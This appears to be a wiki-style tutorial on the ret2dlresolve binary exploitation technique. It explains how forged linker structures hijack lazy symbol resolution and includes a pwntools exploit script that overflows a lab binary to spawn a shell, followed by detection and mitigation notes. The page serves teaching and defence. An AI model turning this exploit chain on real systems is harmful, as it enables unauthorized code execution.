# ret2dlresolve

> Forge the relocation, symbol, and string structures consumed by `_dl_runtime_resolve` so the dynamic linker itself resolves and calls an arbitrary symbol (e.g. `system`) — no libc leak required.

## Mechanism

!!! note "Why it works"
    Under lazy binding, the first call to a PLT stub does not jump to the
    real function. Instead `PLT[0]` pushes the **link_map** (from
    `GOT[1]`) and a **relocation index** (`reloc_arg`), then transfers to
    `_dl_runtime_resolve(link_map, reloc_arg)`. The resolver treats
    `reloc_arg` as an index into the relocation table and follows a chain
    of pointers entirely defined by *data* in read-only-by-convention
    sections:

    ```
    reloc_arg * sizeof(Elf_Rel) + JMPREL  ->  Elf_Rel { r_offset, r_info }
    (r_info >> shift)           * sizeof(Elf_Sym) + SYMTAB  ->  Elf_Sym { st_name, ... }
    st_name                     + STRTAB  ->  "system\0"
    ```

    On i386 `JMPREL` (`.rel.plt`) holds 8-byte `Elf32_Rel` whose
    `r_info = (sym_index << 8) | type`; on x86-64 `.rela.plt` holds
    24-byte `Elf64_Rela` whose `r_info = (sym_index << 32) | type`
    (`type = R_X86_64_JUMP_SLOT = 7`). The invariant attackers abuse:
    **`_dl_runtime_resolve` trusts `reloc_arg` without bounds-checking
    it.** Supply a *large* `reloc_arg` so `reloc_arg * sizeof(Elf_Rel) +
    JMPREL` lands in attacker-controlled memory (typically `.bss`). There
    you stage a fake `Elf_Rel`, a fake `Elf_Sym`, and the string
    `"system"`. The linker dutifully "resolves" your forged symbol and
    calls it — defeating ASLR with **no address leak**, because every
    pointer used is a fixed file offset in a no-PIE binary.

## Walkthrough

!!! warning "Lab only"
    Use a binary you own. Classic target: **32-bit, no-PIE, NX-on,
    Partial RELRO**, with a buffer overflow and a way to write the fake
    structures (often a `read`) into a known writable address.

**1. Inspect the linker tables** the resolver will walk:

```text
$ readelf -d ./vuln | grep -E 'JMPREL|SYMTAB|STRTAB'
 0x00000017 (JMPREL)    0x80482a8
 0x00000006 (SYMTAB)    0x80481cc
 0x00000005 (STRTAB)    0x804823c
$ objdump -d -j .plt ./vuln | head    # PLT[0] pushes GOT[1] then jmps *GOT[2]
```

**2. Let pwntools forge the structures.** `Ret2dlresolvePayload`
computes the fake `Elf_Rel`/`Elf_Sym`/string blob and the crafted
`reloc_arg`, given the symbol and its arguments:

```python
from pwn import *

context.binary = elf = ELF('./vuln')
rop = ROP(elf)

dlresolve = Ret2dlresolvePayload(elf, symbol='system', args=['/bin/sh'])

rop.read(0, dlresolve.data_addr)   # stage fake structs into known memory
rop.ret2dlresolve(dlresolve)       # jump into PLT[0] with forged reloc_arg
print(rop.dump())
```

**3. Deliver overflow + structures.** `dlresolve.payload` is the forged
table blob; `rop.chain()` is the stack that drives `read` then the
resolver:

```python
raw_rop = rop.chain()
p = elf.process()

# overflow buffer (offset 64), then the ROP chain, then the fake structs
p.sendline(fit({
    64: raw_rop,
    200: dlresolve.payload,
}))
p.recvline()
p.interactive()                    # => system("/bin/sh")
```

??? example "What Ret2dlresolvePayload builds (32-bit, conceptual)"
    ```python
    # Fake Elf32_Rel at data_addr:
    fake_rel  = p32(elf.got['read'])           # r_offset (where result is stored)
    fake_rel += p32((sym_index << 8) | 0x7)    # r_info: sym_index + R_386_JMP_SLOT

    # Fake Elf32_Sym, aligned to SYMTAB stride:
    fake_sym  = p32(name_offset)               # st_name -> "system\0" in fake strtab
    fake_sym += p32(0)                         # st_value
    fake_sym += p32(0)                         # st_size
    fake_sym += p8(0x12) + p8(0) + p16(0)      # st_info=GLOBAL/FUNC, st_other=0

    # reloc_arg chosen so reloc_arg*8 + JMPREL == &fake_rel
    ```
    pwntools handles the alignment, the `(reloc_arg)` arithmetic, and the
    `"system"` string placement; doing it by hand is mainly an exercise in
    matching `sizeof(Elf_Rel)`/`sizeof(Elf_Sym)` strides. `st_other` must
    be `0` or the resolver rejects the symbol.

## Detection

- A `reloc_arg` far larger than the binary's real relocation count, or a
  resolution whose `Elf_Rel`/`Elf_Sym` lies in `.bss` rather than the
  read-only linker sections, is the signature.
- Newer glibc (post-2.35-ish) added bounds checks on `reloc_arg` /
  `version index`, breaking the naive large-index form on those builds.

## Mitigation

- **Full RELRO** disables lazy binding entirely (`BIND_NOW`): the GOT is
  resolved and made read-only at startup, so `_dl_runtime_resolve` is
  never reachable from a PLT stub at runtime — the definitive fix. See
  [no-execute-data-execution-prevention](../mitigation/no-execute-data-execution-prevention.md).
- [ASLR/PIE](../mitigation/address-space-layout-randomization.md)
  randomizes the section addresses the technique hardcodes, adding a
  required leak.
- Glibc bounds-checking of `reloc_arg` blocks the out-of-range index.
- Eliminate the [stack-buffer-overflow](stack-buffer-overflow.md) that
  bootstraps the chain.

## References

- [pwntools docs — Ret2dlresolvePayload](https://docs.pwntools.com/en/stable/rop/ret2dlresolve.html)
- [System Failure — ret2dl_resolve internals](https://syst3mfailure.io/ret2dl_resolve/)
